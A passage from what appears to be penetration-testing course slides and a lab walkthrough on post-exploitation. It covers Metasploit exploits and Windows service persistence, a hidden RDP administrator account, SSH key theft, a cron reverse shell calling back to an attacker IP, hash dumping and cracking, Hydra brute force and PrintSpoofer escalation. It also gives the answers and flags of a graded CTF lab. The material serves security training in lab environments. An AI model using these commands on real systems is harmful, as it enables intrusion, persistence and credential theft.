Nmap done: 1 IP address (1 host up) scanned in 67.02 seconds
```

**[3]** Terminal.

```text
msf6 exploit(windows/http/rejetto_hfs_exec) > set RHOSTS 10.2.31.23
RHOSTS => 10.2.31.23
msf6 exploit(windows/http/rejetto_hfs_exec) > exploit
```

## PAGE 49

**[1]** Terminal.

```text
meterpreter > sysinfo
Computer        : WIN-OMCNBKR66MN
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 1
Meterpreter     : x86/windows
meterpreter > getuid
Server username: WIN-OMCNBKR66MN\Administrator
```

**[2]** Terminal.

```text
Module options (exploit/windows/local/persistence_service):

   Name                 Current Setting  Required  Description
   ----                 ---------------  --------  -----------
   REMOTE_EXE_NAME                       no        The remote victim name. Random string as default.
   REMOTE_EXE_PATH                       no        The remote victim exe path to run. Use temp directory as default.
   RETRY_TIME           5                no        The retry time that shell connect failed. 5 seconds as default.
   SERVICE_DESCRIPTION                   no        The description of service. Random string as default.
   SERVICE_NAME                          no        The name of service. Random string as default.
   SESSION              1                yes       The session to run this module on.

Payload options (windows/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  process          yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST     10.10.5.2        yes       The listen address (an interface may be specified)
   LPORT     4433             yes       The listen port

Exploit target:

   Id  Name
   --  ----
   0   Windows
```

**[3]** Terminal.

```text
msf6 exploit(windows/local/persistence_service) > exploit

[*] Started reverse TCP handler on 10.10.5.2:4433
[*] Running module against WIN-OMCNBKR66MN
[+] Meterpreter service exe written to C:\Users\ADMINI~1\AppData\Local\Temp\1\
[*] Creating service SwvjvzXs
[*] Sending stage (175174 bytes) to 10.2.31.23
[*] Cleanup Meterpreter RC File: /root/.msf4/logs/persistence/WIN-OMCNBKR66MN_20220217.3650/WIN-OMCNBKR66MN_20220217.3650.rc
[*] Meterpreter session 2 opened (10.10.5.2:4433 -> 10.2.31.23:49222) at 2022-02-17 02:36:50 +0530
```

## PAGE 50

**[1]** Terminal.

```text
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
meterpreter > exit
[*] Shutting down Meterpreter...
```

**[2]** Terminal.

```text
msf6 exploit(windows/local/persistence_service) > set LHOST eth1
LHOST => 10.10.5.2
msf6 exploit(windows/local/persistence_service) > set LPORT 4433
LPORT => 4433
msf6 exploit(windows/local/persistence_service) > exploit
[*] Started reverse TCP handler on 10.10.5.2:4433
[*] Sending stage (175174 bytes) to 10.2.31.23
[*] Meterpreter session 1 opened (10.10.5.2:4433 -> 10.2.31.23:49235) at 2022-02-17 02:40:24 +0530

meterpreter > sysinfo
Computer        : WIN-OMCNBKR66MN
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 1
Meterpreter     : x86/windows
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

**[3]** Slide title.

Demo: Persistence Via RDP

**[4]** Terminal.

```text
root@attackdefense:~# nmap -sV 10.2.18.93

Starting Nmap 7.91 ( https://nmap.org ) at 2022-02-17 03:04 IST
Nmap scan report for 10.2.18.93
Host is up (0.0024s latency).
Not shown: 996 closed ports

PORT    STATE SERVICE       VERSION
80/tcp  open  http          BadBlue httpd 2.7
135/tcp open  msrpc         Microsoft Windows RPC
139/tcp open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds?

Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

## PAGE 51

**[1]** Terminal.

```text
msf6 exploit(windows/http/badblue_passthru) > exploit

[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Trying target BadBlue EE 2.7 Universal...
[*] Sending stage (175174 bytes) to 10.2.18.93
[*] Meterpreter session 1 opened (10.10.5.2:4444 -> 10.2.18.93:49715) at 2022-02-17 03:06:33 +0530

meterpreter > getuid
Server username: ATTACKDEFENSE\Administrator
```

**[2]** Terminal.

```text
meterpreter > getuid
Server username: ATTACKDEFENSE\Administrator
meterpreter > sysinfo
Computer        : ATTACKDEFENSE
OS              : Windows 2016+ (10.0 Build 17763).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 1
Meterpreter     : x86/windows
meterpreter > pgrep explorer
4072
meterpreter > migrate 4072
[*] Migrating from 3344 to 4072...
[*] Migration completed successfully.
meterpreter > sysinfo
Computer        : ATTACKDEFENSE
OS              : Windows 2016+ (10.0 Build 17763).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 1
Meterpreter     : x64/windows
```

## PAGE 52

**[1]** Terminal.

```text
meterpreter > run getgui -e -u alexis -p hacker_123321

[!] Meterpreter scripts are deprecated. Try post/windows/manage/enable_rdp.
[!] Example: run post/windows/manage/enable_rdp OPTION=value [...]
[*] Windows Remote Desktop Configuration Meterpreter Script by Darkoperator
[*] Carlos Perez carlos_perez@darkoperator.com
[*] Enabling Remote Desktop
[*]     RDP is disabled; enabling it
[*] Setting Terminal Services service startup mode
[*]     The Terminal Services service is not set to auto, changing it to auto ...
[*]     Opening port in local firewall if necessary
[*] Setting user account for logon
[*]     Adding User: alexis with Password: hacker_123321
[*]     Hiding user from Windows Login screen
[*]     Adding User: alexis to local group 'Remote Desktop Users'
[*]     Adding User: alexis to local group 'Administrators'
[*] You can now login with the created user
[*] For cleanup use command: run multi_console_command -r /root/.msf4/logs/scripts/getgui/clean_up__20220217.1036.rc
```

**[2]** Terminal.

```text
root@attackdefense:~# xfreerdp /u:alexis /p:hacker_123321 /v:10.2.18.93
```

**[3]** Persistence Via SSH Keys.

- Linux is typically deployed as a server operating system and as a result, Linux servers are typically accessed remotely via services/protocols such as SSH.
- If SSH is enabled and running on a Linux system you have compromised, you can take advantage of the SSH configuration to establish persistent access on the target system.
- In most cases Linux servers will have key-based authentication enabled for the SSH service, allowing users to access the Linux system remotely without the need for a password.
- After gaining access to a Linux system, we can transfer the SSH private key of a specific user account to our system and use that SSH private key for all future, authentication and access.

**[4]** Terminal.

```text
root@attackdefense:~# scp student@192.63.238.3:~/.ssh/id_rsa .
student@192.63.238.3's password:
id_rsa                                    100% 1679     2.4MB/s   00:00
```

**[5]** Terminal.

```text
root@attackdefense:~# chmod 400 id_rsa
```

**[6]** Terminal.

```text
root@attackdefense:~# ssh -i id_rsa student@192.63.238.3
```

## PAGE 53

**[1]** Persistence Via Cron Jobs.

- Linux implements task scheduling through a utility called Cron. Cron is a time-based service that runs applications, scripts and other commands repeatedly on a specified schedule.
- An application, or script that has been configured to be run repeatedly with Cron is known as a Cron job.
- We can use cron jobs to execute a command or script at a fixed interval to ensure we have persistent access to the target system.

**[2]** Terminal.

```text
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the 'crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

# m h dom mon dow user  command
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
```

**[3]** Terminal.

```text
student@victim-1:~$ echo "* * * * * /bin/bash -c 'bash -i >& /dev/tcp/192.166.95.2/1234 0>&1'" > cron
student@victim-1:~$ cat cron
* * * * * /bin/bash -c 'bash -i >& /dev/tcp/192.166.95.2/1234 0>&1'
student@victim-1:~$ crontab -i cron
student@victim-1:~$ crontab -l
* * * * * /bin/bash -c 'bash -i >& /dev/tcp/192.166.95.2/1234 0>&1'
```

## PAGE 54

**[1]** Windows Password Hashes.

- The Windows OS stores hashed user account passwords locally in the SAM (Security Accounts Manager) database.
- Hashing is the process of converting a piece of data into another value. A hashing function or algorithm is used to generate the new value. The result of a hashing algorithm is known as a hash or hash value.
- Authentication and verification of user credentials is facilitated by the Local Security Authority (LSA).
- Windows versions up to Windows Server 2003 utilize two different types of hashes: LM and NTLM.
- Windows disables LM hashing and utilizes NTLM hashing from Windows Vista onwards.

**[2]** SAM Database.

- SAM (Security Account Manager) is a database file that is responsible for managing user accounts and passwords on Windows. All user account passwords stored in the SAM database are hashed.
- The SAM database file cannot be copied while the operating system is running.
- The Windows NT kernel keeps the SAM database file locked and as a result, attackers typically utilize in-memory techniques and tools to dump SAM hashes from the LSASS process.
- In modern versions of Windows, the SAM database is encrypted with a syskey.

Note: Elevated/Administrative privileges are required in order to access and interact with the LSASS process.

## PAGE 55

**[1]** NTLM (NTHash).

- NTLM is a collection of authentication protocols that are utilized in Windows to facilitate authentication between computers. The authentication process involves using a valid username and password to authenticate successfully.
- From Windows Vista onwards, Windows disables LM hashing and utilizes NTLM hashing.
- When a user account is created, it is encrypted using the MD4 hashing algorithm, while the original password is disposed of.
- NTLM improves upon LM in the following ways:
  - Does not split the hash in to two chunks.
  - Case sensitive.
  - Allows the use of symbols and unicode characters.

**[2]** Dumping & Cracking NTLM Hashes.

- We can dump Windows password hashes by leveraging various utilities like:
  - The inbuilt meterpreter "hashdump" command
  - Mimikatz
- After we have dumped the hashes, we can crack them through the use of the following utilities:
  - John The Ripper
  - Hashcat

**[3]** Terminal.

```text
msf6 exploit(windows/http/badblue_passthru) > set RHOSTS 10.2.19.189
RHOSTS => 10.2.19.189
msf6 exploit(windows/http/badblue_passthru) > exploit
```

## PAGE 56

**[1]** Terminal.

```text
meterpreter > sysinfo
Computer        : WIN-OMCNBKR66MN
OS              : Windows 2012 R2 (6.3 Build 9600).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 1
Meterpreter     : x86/windows
meterpreter > getuid
Server username: WIN-OMCNBKR66MN\Administrator
```

## PAGE 57

**[1]** Privilege list.

- SeBackupPrivilege
- SeChangeNotifyPrivilege
- SeCreateGlobalPrivilege
- SeCreatePagefilePrivilege
- SeCreateSymbolicLinkPrivilege
- SeDebugPrivilege
- SeImpersonatePrivilege
- SeIncreaseBasePriorityPrivilege
- SeIncreaseQuotaPrivilege
- SeIncreaseWorkingSetPrivilege
- SeLoadDriverPrivilege
- SeManageVolumePrivilege
- SeProfileSingleProcessPrivilege
- SeRemoteShutdownPrivilege
- SeRestorePrivilege
- SeSecurityPrivilege
- SeShutdownPrivilege
- SeSystemEnvironmentPrivilege
- SeSystemProfilePrivilege
- SeSystemtimePrivilege
- SeTakeOwnershipPrivilege
- SeTimeZonePrivilege
- SeUndockPrivilege

## PAGE 58

**[1]** Terminal.

```text
meterpreter > pgrep lsass
708
meterpreter > migrate 708
[*] Migrating from 2760 to 708...
```

**[2]** Terminal.

```text
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c:::
bob:1009:aad3b435b51404eeaad3b435b51404ee:5835048ce94ad0564e29a924a03510ef:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::

meterpreter > shell
Process 3004 created.
Channel 1 created.
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.

C:\Windows\system32>net user

User accounts for \\
-------------------------------------------------------------------------------
Administrator            bob                      Guest
The command completed with one or more errors.
```

**[3]** Terminal.

```text
root@attackdefense:~/Desktop# cat hashes.txt
Administrator:500:aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c:::
bob:1009:aad3b435b51404eeaad3b435b51404ee:5835048ce94ad0564e29a924a03510ef:::
```

**[4]** Terminal.

```text
root@attackdefense:~/Desktop# john --format=NT hashes.txt

Using default input encoding: UTF-8
Loaded 2 password hashes with no different salts (NT [MD4 256/256 AVX2 8x3])
Warning: no OpenMP support for this hash type, consider --fork=48
Proceeding with single, rules:Single
Press 'q' or Ctrl-C to abort, almost any other key for status
Warning: Only 8 candidates buffered for the current salt, minimum 24 needed for performance.
Warning: Only 6 candidates buffered for the current salt, minimum 24 needed for performance.
Almost done: Processing the remaining buffered candidate passwords, if any.
Warning: Only 10 candidates buffered for the current salt, minimum 24 needed for performance.
Proceeding with wordlist:/usr/share/john/password.lst, rules:Wordlist
password1        (bob)
password         (Administrator)
2g 0:00:00:00 DONE 2/3 (2022-02-19 03:05) 200.0g/s 193000p/s 193000c/s 386000C/s 123456..knight
Use the "--show --format=NT" options to display all of the cracked passwords reliably
Session completed
```

**[5]** Terminal.

```text
root@attackdefense:~/Desktop# john --format=NT hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

**[6]** Terminal.

```text
root@attackdefense:~/Desktop# hashcat -a 3 -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt
```

## PAGE 59

**[1]** Lab brief, CTF 2.

Host & Network Penetration Testing: Post-Exploitation CTF 2

Skills you've gained in this course through real-world scenarios. Each lab presents practical tasks that require you to apply what you've learned. Unlike other INE labs, solutions are not provided, challenging you to demonstrate your understanding and problem-solving abilities. Your performance is graded, allowing you to track progress and measure skill growth over time.

Lab Environment

A target machine is accessible at target.ine.local. Identify the services and capture the flags.

- Flag 1: An insecure ssh user named alice lurks in the system.
- Flag 2: Using the hashdump file discovered in the previous challenge, can you crack the hashes and compromise a user?
- Flag 3: Can you escalate privileges and read the flag in C://Windows//System32//config directory?
- Flag 4: Looks like the flag present in the Administrator's home denies direct access.

The following will be useful:

- Wordlist: /usr/share/wordlists/metasploit/unix_passwords.txt
- Tool: /root/Desktop/PrintSpoofer.exe

Tools

- Nmap
- Hydra
- John The Ripper
- PrintSpoofer

**[2]** Terminal.

```text
nmap -sS -Pn -A -p- target.ine.local

Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-11-30 18:55 IST
Nmap scan report for target.ine.local (10.5.25.118)
Host is up (0.0023s latency).
Not shown: 65524 closed tcp ports (reset)

PORT      STATE SERVICE       VERSION
22/tcp    open  ssh           OpenSSH for_Windows_9.5 (protocol 2.0)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
3389/tcp  open  ssl/ms-wbt-server?
| ssl-cert: Subject: commonName=WIN-GQ7PTVEC6HL
| Not valid before: 2026-08-19T11:02:43
|_Not valid after:  2027-02-18T11:02:43
| rdp-ntlm-info:
|   Target_Name: WIN-GQ7PTVEC6HL
|   NetBIOS_Domain_Name: WIN-GQ7PTVEC6HL
|   NetBIOS_Computer_Name: WIN-GQ7PTVEC6HL
|   DNS_Domain_Name: WIN-GQ7PTVEC6HL
|   DNS_Computer_Name: WIN-GQ7PTVEC6HL
|   Product_Version: 6.3.9600
|_  System_Time: 2026-11-30T13:27:25+00:00
|_ssl-date: 2026-11-30T13:27:33+00:00; 0s from scanner time.
49152/tcp open  msrpc         Microsoft Windows RPC
49153/tcp open  msrpc         Microsoft Windows RPC
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49171/tcp open  msrpc         Microsoft Windows RPC
49183/tcp open  msrpc         Microsoft Windows RPC
```

## PAGE 60

**[1]** Terminal.

```text
Network Distance: 3 hops

Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-11-30T13:27:26
|_  start_date: 2026-11-30T13:10:21
| smb2-security-mode:
|   3:0:2:
|_  Message signing enabled but not required

TRACEROUTE (using port 1720/tcp)
HOP RTT      ADDRESS
1   0.04 ms  ap-south-1b (10.10.47.1)
2   ...
3   3.38 ms  target.ine.local (10.5.25.118)
```

**[2]** Terminal.

```text
hydra -l alice -P /usr/share/wordlists/metasploit/unix_passwords.txt ssh://target.ine.local

Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-11-30 19:04:24
[WARNING] Many SSH configurations limit the number of parallel tasks, it is recommended to reduce the tasks: use -t 4
[DATA] max 16 tasks per 1 server, overall 16 tasks, 1009 login tries (l:1/p:1009), ~64 tries per task
[DATA] attacking ssh://target.ine.local:22/
[22][ssh] host: target.ine.local   login: alice   password: princess1
```

**[3]** Terminal.

```text
ssh alice@target.ine.local
# password: princess1
The authenticity of host 'target.ine.local (10.5.25.118)' can't be established.
ED25519 key fingerprint is SHA256:tOW1vEytMpPsHk2Vr/ymgLKRcnQHLwz2i25xQwC+0ZU.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'target.ine.local' (ED25519) to the list of known hosts.
alice@target.ine.local's password:
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.

alice@WIN-GQ7PTVEC6HL C:\Users\alice>
```

**[4]** Terminal.

```text
alice@WIN-GQ7PTVEC6HL C:\Users\alice>type flag1.txt
777fe287382646c7a641a5eb3ae1e2aa
```

## PAGE 61

**[1]** Terminal.

```text
alice@WIN-GQ7PTVEC6HL C:\Users\alice>net user

User accounts for \\WIN-GQ7PTVEC6HL

-------------------------------------------------------------------------------
Administrator            alice                    bonney
brock                    broody                   calvin
casey                    charlie                  charlot
chloe                    colin                    david
derek                    dexter                   elizabeth
Guest                    haley                    harry
jake                     jerry                    john
karen                    larry                    laura
molly                    paul                     ruthy
sabrina                  sherry                   ssm-user
timothy                  warren                   william
The command completed successfully.

alice@WIN-GQ7PTVEC6HL C:\Users\alice>systeminfo
ERROR: Access denied

alice@WIN-GQ7PTVEC6HL C:\Users\alice>sysinfo
'sysinfo' is not recognized as an internal or external command,
operable program or batch file.
```

**[2]** Terminal.

```text
cd /root
scp 'alice@target.ine.local:C:/Users/alice/hashdump.txt' .
alice@target.ine.local's password:
hashdump.txt
```

## PAGE 62

**[1]** Terminal.

```text
cat hashdump.txt
alice:1015:aad3b435b51404eeaad3b435b51404ee:8883a4229c5553c9cca6856a53011e4c:::
bonney:1035:aad3b435b51404eeaad3b435b51404ee:281155baf68f6a9089146311a77d6d7c:::
brock:1037:aad3b435b51404eeaad3b435b51404ee:a45976f0c06a5d0b3e7223f05a76e4b5:::
broody:1022:aad3b435b51404eeaad3b435b51404ee:dc8c3ea7447407533af8575d0f3080bb:::
calvin:1036:aad3b435b51404eeaad3b435b51404ee:bed709ba1a1a570d47c8993f7b812ee8:::
casey:1040:aad3b435b51404eeaad3b435b51404ee:7e1718a7e439f61441d35f72e3b93da6:::
charlie:1029:aad3b435b51404eeaad3b435b51404ee:d481400542588758a2d37d9267a8ecf5:::
charlot:1038:aad3b435b51404eeaad3b435b51404ee:388df8e543c27c6c8498aee58198ebce:::
chloe:1018:aad3b435b51404eeaad3b435b51404ee:037c2978b606bafb2e1495a0e6de3180:::
colin:1020:aad3b435b51404eeaad3b435b51404ee:59b1564a32d45f7f9ab4f206e816b19f:::
david:1016:aad3b435b51404eeaad3b435b51404ee:ca8e025e9893e8ce3d2cbf847fc56814:::
derek:1032:aad3b435b51404eeaad3b435b51404ee:811f3a3aa4e96d4012229452a706828e:::
dexter:1043:aad3b435b51404eeaad3b435b51404ee:a85472bce5f04a9e464a4d2ec20f862f:::
elizabeth:1031:aad3b435b51404eeaad3b435b51404ee:f3c4214c99bb438ad82de744cb1d276c:::
haley:1030:aad3b435b51404eeaad3b435b51404ee:05cd20309cacd9d5680f78e6a59d578c:::
harry:1041:aad3b435b51404eeaad3b435b51404ee:ec628349a07c8bff5e81c497732f852c:::
jake:1026:aad3b435b51404eeaad3b435b51404ee:00d1b39ee2d85c0bdef9c3817c8fa090:::
jerry:1044:aad3b435b51404eeaad3b435b51404ee:17cb234cb58cd6b74e33013e46f1b12e:::
john:1017:aad3b435b51404eeaad3b435b51404ee:249934368a06559767bcbbc8a2596044:::
karen:1034:aad3b435b51404eeaad3b435b51404ee:079f7e374681d9394fd560ed11f6a212:::
larry:1039:aad3b435b51404eeaad3b435b51404ee:035c7acd2a04ad7a11df400b1933c4fc:::
laura:1028:aad3b435b51404eeaad3b435b51404ee:34c1da1107e8abe2f4045dc6b9a0fb4d3:::
molly:1033:aad3b435b51404eeaad3b435b51404ee:3502da9acfd4b961e9baf41d784c7ff2d:::
paul:1027:aad3b435b51404eeaad3b435b51404ee:ab7de9a600e3f6cd702e5dd46b026790:::
ruthy:1021:aad3b435b51404eeaad3b435b51404ee:f395f60844e01192225addcea30a29a4:::
sabrina:1042:aad3b435b51404eeaad3b435b51404ee:ad127b19268ac373645905190411637e:::
sherry:1025:aad3b435b51404eeaad3b435b51404ee:bf725db5fbddd83f98772c783d01507f:::
timothy:1024:aad3b435b51404eeaad3b435b51404ee:852939286b8c258ad0aeb103870d05f4:::
warren:1023:aad3b435b51404eeaad3b435b51404ee:ab21fb0a04f9d04eb56b2a274fa3b128:::
william:1019:aad3b435b51404eeaad3b435b51404ee:259e57531549fef4486d6a77285197b2:::
```

**[2]** Terminal.

```text
john --format=NT --wordlist=/usr/share/wordlists/metasploit/unix_passwords.txt hashdump.txt
john --show --format=NT hashdump.txt

Created directory: /root/.john
Using default input encoding: UTF-8
Loaded 30 password hashes with no different salts (NT [MD4 256/256 AVX2 8x3])
Warning: no OpenMP support for this hash type, consider --fork=48
Press 'q' or Ctrl-C to abort, almost any other key for status
princess1        (alice)
orange           (david)
2g 0:00:00:00 DONE (2026-11-30 19:11) 200.0g/s 100900p/s 100900c/s 2863KC/s twinkle..vagrant
Use the "--show --format=NT" options to display all of the cracked passwords reliably
Session completed.

alice:princess1:1015:aad3b435b51404eeaad3b435b51404ee:8883a4229c5553c9cca6856a53011e4c:::
david:orange:1016:aad3b435b51404eeaad3b435b51404ee:ca8e025e9893e8ce3d2cbf847fc56814:::

2 password hashes cracked, 28 left
```

## PAGE 63

**[1]** Terminal.

```text
david@WIN-GQ7PTVEC6HL C:\Users\david>whoami /priv

PRIVILEGES INFORMATION
======================

Privilege Name                Description                               State
============================= ========================================= ========
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Enabled
```

**[2]** Terminal.

```text
scp PrintSpoofer64.exe david@target.ine.local:C:/Users/david/PrintSpoofer.exe
david@target.ine.local's password:
PrintSpoofer64.exe
```

**[3]** Terminal.

```text
david@WIN-GQ7PTVEC6HL C:\Users\david>PrintSpoofer.exe -i -c cmd
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
```

## PAGE 64

**[1]** Terminal.

```text
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
nt authority\system

C:\Windows\system32>dir C:\Windows\System32\config
 Volume in drive C has no label.
 Volume Serial Number is AEDF-99BD

 Directory of C:\Windows\System32\config

11/30/2026  01:13 PM    <DIR>          .
11/30/2026  01:13 PM    <DIR>          ..
05/09/2014  12:52 AM           262,144 BCD-Template
11/30/2026  01:13 PM        93,585,408 COMPONENTS
08/22/2013  01:25 PM                 0 COMPONENTS.LOG
08/20/2026  11:18 AM           524,288 DEFAULT
08/22/2013  01:25 PM                 0 DEFAULT.LOG
11/30/2026  01:23 PM         4,521,984 DRIVERS
11/30/2026  01:11 PM                34 flag3.txt
08/22/2013  01:29 PM               164 FP
08/22/2013  01:25 PM    <DIR>          Journal
11/30/2026  01:20 PM    <DIR>          RegBack
08/20/2026  11:18 AM           262,144 SAM
08/20/2026  11:18 AM           262,144 SECURITY
08/22/2013  01:25 PM                 0 SECURITY.LOG
08/20/2026  11:18 AM        68,943,872 SOFTWARE
08/22/2013  01:25 PM                 0 SOFTWARE.LOG
08/20/2026  11:18 AM        12,582,912 SYSTEM
08/22/2013  01:25 PM                 0 SYSTEM.LOG
06/20/2014  07:56 PM    <DIR>          systemprofile
03/18/2014  10:32 AM    <DIR>          TxR
              15 File(s)    180,945,094 bytes
               6 Dir(s)     122,183,680 bytes free

C:\Windows\system32>type flag3.txt
The system cannot find the file specified.

C:\Windows\system32>cd C:\Windows\System32\config
C:\Windows\System32\config>type flag3.txt
d62fe23a8a644defbd21fd3d0d8206ed
```

## PAGE 65

**[1]** Terminal.

```text
C:\Windows\System32\config>cd C:\Users\Administrator
C:\Users\Administrator>dir
 Volume in drive C has no label.
 Volume Serial Number is AEDF-99BD

 Directory of C:\Users\Administrator

01/09/2025  06:37 AM    <DIR>          .
01/09/2025  06:37 AM    <DIR>          ..
01/09/2025  06:37 AM    <DIR>          Contacts
01/09/2025  06:37 AM    <DIR>          Desktop
01/09/2025  06:37 AM    <DIR>          Documents
01/09/2025  06:37 AM    <DIR>          Downloads
01/09/2025  06:37 AM    <DIR>          Favorites
06/19/2024  10:17 AM    <DIR>          flag
01/09/2025  06:37 AM    <DIR>          Links
01/09/2025  06:37 AM    <DIR>          Music
01/09/2025  06:37 AM    <DIR>          Pictures
01/09/2025  06:37 AM    <DIR>          Saved Games
01/09/2025  06:37 AM    <DIR>          Searches
01/09/2025  06:37 AM    <DIR>          Videos
               0 File(s)              0 bytes
              14 Dir(s)     122,183,680 bytes free

C:\Users\Administrator>cd flag
Access is denied.
```

## PAGE 66

**[1]** Terminal.

```text
C:\Users\Administrator>icacls flag
flag NT AUTHORITY\SYSTEM:(OI)(CI)(DENY)(RX)
     NT AUTHORITY\SYSTEM:(I)(OI)(CI)(F)
     BUILTIN\Administrators:(I)(OI)(CI)(F)
     WIN-GQ7PTVEC6HL\Administrator:(I)(OI)(CI)(F)

Successfully processed 1 files; Failed processing 0 files

C:\Users\Administrator>icacls flag /remove:d "NT AUTHORITY\SYSTEM"
processed file: flag
Successfully processed 1 files; Failed processing 0 files

C:\Users\Administrator>cd flag
C:\Users\Administrator\flag>type flag4.txt
0ba30cb2a2874f169f90465db0d36616
```

**[2]** Explanation slide.

2. The Flaw: SeImpersonatePrivilege

As david, you ran whoami /priv and saw:

SeImpersonatePrivilege - Impersonate a client after authentication - Enabled

This privilege is usually given to service accounts (like IIS, SQL server, or standard users configured by admins). It means, "David is allowed to impersonate any user who connects to his process."

The vulnerability: If you have this privilege, and you can trick a highly privileged user (like NT AUTHORITY\SYSTEM) into connecting to your malicious process, you can capture their token and become SYSTEM.

3. The Technique: PrintSpoofer (Named Pipe Impersonation)

How do you force SYSTEM to connect to you? Windows has a service called the Print Spooler (running as SYSTEM) which handles printing.

1. You run PrintSpoofer.exe. It creates a fake "Named Pipe" (a communication channel) on your machine, pretending to be a printer.
2. PrintSpoofer tricks the Spooler service into connecting to your fake printer pipe.
3. When the Spooler connects, it sends its SYSTEM Access Token to authenticate.
4. PrintSpoofer catches this token, duplicates it, and uses it to spawn a new cmd.exe.
5. That cmd.exe now runs as nt authority\system.

## PAGE 67

**[1]** Linux Password Hashes.

- Linux has multi-user support and as a result, multiple users can access the system simultaneously. This can be seen as both an advantage and disadvantage from a security perspective, in that, multiple accounts offer multiple access vectors for attackers and therefore increase the overall risk of the server.
- All of the information for all accounts on Linux is stored in the passwd file located in: /etc/passwd
- We cannot view the passwords for the users in the passwd file because they are encrypted and the passwd file is readable by any user on the system.
- All the encrypted passwords for the users are stored in the shadow file. it can be found in the following directory: /etc/shadow
- The shadow file can only be accessed and read by the root account, this is a very important security feature as it prevents other accounts on the system from accessing the hashed passwords.

**[2]** Linux Password Hashes.

- The shadow file gives us information in regards to the hashing algorithm that is being used and the password hash, this is very helpful as we are able to determine the type of hashing algorithm that is being used and its strength. We can determine this by looking at the number after the username encapsulated by the dollar symbol ($).

| Prefix | Hashing Algorithm |
| --- | --- |
| $1 | MD5 |
| $2 | Blowfish |
| $5 | SHA-256 |
| $6 | SHA-512 |

## PAGE 68

**[1]** Terminal.

```text
root@attackdefense:~# nmap -sV 192.234.199.3

Starting Nmap 7.70 ( https://nmap.org ) at 2022-02-18 23:06 UTC
Nmap scan report for target-1 (192.234.199.3)
Host is up (0.00011s latency).
Not shown: 999 closed ports

PORT   STATE SERVICE VERSION
21/tcp open  ftp     ProFTPD 1.3.3c

MAC Address: 02:42:C0:EA:C7:03 (Unknown)
Service Info: OS: Unix
```

**[2]** Terminal.

```text
msf5 exploit(unix/ftp/proftpd_133c_backdoor) > exploit
```

**[3]** Terminal.

```text
/bin/bash -i
bash: cannot set terminal process group (9): Inappropriate ioctl for device
bash: no job control in this shell
root@victim-1:/# cat /etc/shadow
root:$6$sgewtGbw$ihhoUYASuXTh7Dmw0adpC7a3fBGkf9hkOQCffBQRMIF8/0w6g/Mh4jMWJ0yEFiZyqVQhZ4.vuS8X0yq.hLQBb.:18348:0:99999:7:::
daemon:*:18311:0:99999:7:::
```

**[4]** Terminal.

```text
msf5 post(linux/gather/hashdump) > run

[+] root:$6$sgewtGbw$ihhoUYASuXTh7Dmw0adpC7a3fBGkf9hkOQCffBQRMIF8/0w6g/Mh4jMWJ0yEFiZyqVQhZ4.vuS8X0yq.hLQBb.:0:0:root:/root:/bin/bash
[+] Unshadowed Password File:
[*] Post module execution completed
```

**[5]** Terminal.

```text
msf5 post(linux/gather/hashdump) > exit -y

root@attackdefense:~# gzip -d /usr/share/wordlists/rockyou.txt.gz

root@attackdefense:~# john --format=sha512crypt /root/.msf4/loot/20220218231152_default_192.234.199.3_linux.hashes_906024.txt --wordlist=/usr/share/wordlists/rockyou.txt

Created directory: /root/.john
Using default input encoding: UTF-8
Loaded 1 password hash (sha512crypt, crypt(3) $6$ [SHA512 256/256 AVX2 4x])
Cost 1 (iteration count) is 5000 for all loaded hashes
Will run 48 OpenMP threads
```

## PAGE 69

**[1]** Terminal.

Commands:

```text
use post/linux/gather/hashdump
set SESSION 1
